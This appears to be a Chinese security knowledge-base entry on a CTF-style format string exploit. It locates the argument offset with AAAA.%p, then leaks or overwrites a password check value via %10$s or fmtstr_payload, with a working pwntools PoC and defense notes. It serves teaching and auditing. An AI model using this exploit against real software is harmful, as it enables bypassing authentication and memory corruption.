---
id: binary-pwn-format-string-stack-position-s-leak-random-password
title: 格式化字符串定位参数偏移（AAAA.%p）后用 %N$s 读栈上校验值：猜随机数/密码门禁的泄露绕过
type: scenario
domain: binary
path: binary/pwn/format-string
technique: format-string-position-s-leak-stack-check-value
tags:
- pwn
- format-string
- stack-leak
- i386
- canary
- nx
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1371
  verified_at: '2026-12-18T17:48:34+08:00'
  notes: 已对照原文文字核对：AAAA 位于第 10 个参数、p32(0x804A048)+'#'+'%10'+'#' 泄 4 字节 u32 回填、偶发失败因随机数占 8 字节、fmtstr_payload(10,{p_pwd:1}) 改值路线均一致。
url: /docs/binary/pwn/format-string/binary-pwn-format-string-stack-position-s-leak-random-password/
draft: false
kb_aliases:
- '%N$s 泄漏栈上密码'
- 格式化字符串读随机数
- AAAA.%p 定位格式化字符串偏移
- 格式化字符串猜数绕过
---

## 一句话结论

程序把 `printf(name)` 当格式化字符串、又要你猜一个随机数/密码时，先用 `AAAA-%p-%p-...` 数出 `0x41414141` 出现在第 N 个参数位置（本例第 10 个），再发 `p32(目标地址)+'#'+'%10$s'+'#'` 用 `%10$s` 把该地址处的校验值当字符串读出（4 字节 `u32`），回填即可通过；也可用 `fmtstr_payload(N, {addr: 1})` 直接把门禁值改小。

## 原理

- 格式化字符串漏洞 `printf(buf)` 时，`%N$p` 会按位置打印栈上的第 N 个参数；输入里以 `AAAA` 开头的 4 字节落在栈上时，输出中出现 `0x41414141` 就说明格式化串缓冲在栈上的参数序号是 N（本例为 10），后续的 `%N$s` 就能以该位置为指针解引用读内存。
- 把目标变量的地址 `p32(addr)` 放在格式化串开头（其本身落在第 N 个参数槽），后面跟 `%N$s`：`printf` 会把 `addr` 当 char* 打印，从而读出变量内容。上下加 `#` 等分隔符便于 `recvuntil` 截取。
- 读 4 字节后用 `u32()` 转成整数作为猜测值发送；随机数过大时只读 4 字节会失败（小概率），可多连几次或直接改写。
- 另一条路：`fmtstr_payload(10, {p_pwd: 1})` 用 `%n` 直接把“正确值”改成 1，再发送 `1` 通过比较——不需要泄漏，也不受随机数大小影响。

## 触发条件

- 32 位 ELF，格式化字符串漏洞（用户输入直接当格式串），Canary/NX 可开，无栈溢出可用也可。
- 程序以随机数/密码比较作为门禁（输入正确即执行敏感操作）。
- 门禁变量地址已知（无 PIE 或可泄漏）。
- 格式化串缓冲位于栈上（否则需要另找指针链）。

## 利用步骤

1. 发送 `AAAA-%p-%p-%p-%p-...`（足够多），在输出中找 `0x41414141` 的位置 → 格式化串参数序号 N（如 10）。
2. 发 `p32(addr) + b'#' + b'%10$s' + b'#'`；`recvuntil(b'#')` 两次截取中间 4 字节，`u32(...)` 得密码/随机数。
3. 发送 `str(password)` 通过校验（或 `fmtstr_payload(10, {addr: 1})` 把比较值改成 1 后发 `1`）。
4. 失败原因排查：若随机数为 8 字节而只泄漏 4 字节，多试几次等随机数落 4 字节内，或改用 `%n` 改值。

## PoC

```python
from pwn import *
context(arch='i386', os='linux')
p = process('./chall')
addr = 0x0804A048                      # 校验值/密码变量地址

# 第 1 步：定位偏移（手工看：0x41414141 在第 10 个）
p.sendline(b'AAAA-' + b'%p-' * 20)

# 第 2 步：%10$s 读出值
p.recvuntil(b'name ? ')
p.sendline(p32(addr) + b'#' + b'%10$s' + b'#')
p.recvuntil(b'#'); r = p.recvuntil(b'#')
password = u32(r[:4])

# 第 3 步：回填
p.recvuntil(b'password :'); p.sendline(str(password).encode())
p.interactive()

# 替代（用 %n 直接改值）：
# pay = fmtstr_payload(10, {addr: 1}); p.sendline(pay); ...; p.sendline(b'1')
```

## 变体与关联

- 变体：改写门禁值/返回地址/`exit@got` 等（[[binary-pwn-format-string-got-hijack]]）；或单次 `%n`/`%hhn` 改栈返回地址（[[binary-pwn-format-string-one-shot-stack-return-address-two-n-writes]]）。
- 变体：格式化串不在栈上需借 ebp 链间接读写（[[binary-pwn-format-string-nonstack-pointer-chain-got-overwrite]]）。
- 关联：[[binary-pwn-format-string-stack-leak-hhn-return-onegadget]]、[[binary-pwn-format-string-4byte-stack-leak-rand-gated-ret2stack-shellcode]]、[[binary-pwn-format-string-64bit-address-appended-align-ascending-write]]。

## 检测与防御

- 防御：用 `printf("%s", buf)` 或固定格式串；开启 FORTIFY_SOURCE；门禁用不可预测的强随机并配合限速；Canary + PIE + ASLR。
- 检测：静态审计中用户输入直接进入 `printf`/`fprintf`/`sprintf` 作为格式串；运行时输出中出现超长 `%p` 链或 `0x41414141` 类模式。
